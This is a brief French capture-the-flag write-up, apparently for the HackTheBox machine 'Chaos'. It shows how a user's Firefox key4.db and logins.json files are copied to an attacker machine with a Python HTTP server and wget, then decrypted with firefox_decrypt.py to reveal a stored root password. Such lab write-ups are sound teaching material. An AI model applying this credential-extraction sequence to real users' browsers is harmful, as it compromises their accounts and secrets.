---
icon: key
---

# Extraction des identifiants du profil Firefox

## **Extraction des Credentials Firefox**

Dans le dossier `.mozilla` d’Ayush, nous trouvons `key4.db` et `logins.json`.

<figure><img src="../.gitbook/assets/{ABE56395-52E7-47A5-A158-2751DAA891DF}.png" alt=""><figcaption></figcaption></figure>

Nous les transférons vers notre machine :

<figure><img src="../.gitbook/assets/image (2879).png" alt=""><figcaption></figcaption></figure>

```bash
python3 -m http.server 8080
wget -r chaos.htb:8080
```

<figure><img src="../.gitbook/assets/{7F048C52-413C-411D-AA78-D13832493613}.png" alt=""><figcaption></figcaption></figure>

Déchiffrement des identifiants avec `firefox_decrypt.py` :

{% embed url="https://github.com/unode/firefox_decrypt" %}

```bash
python3 firefox_decrypt.py chaos.htb:8080
```

Nous entrons `jiujitsu` comme mot de passe principal et récupérons :

<figure><img src="../.gitbook/assets/{CC0C45D8-BED8-4DDE-A59A-21B9B6FD2174}.png" alt=""><figcaption></figcaption></figure>

> Mot de passe principal pour le profil chaos.htb:8080/bzo7sjt1.default
>
> Website: https://chaos.htb:10000
>
> Username: 'root' Password: 'Thiv8wrej\~
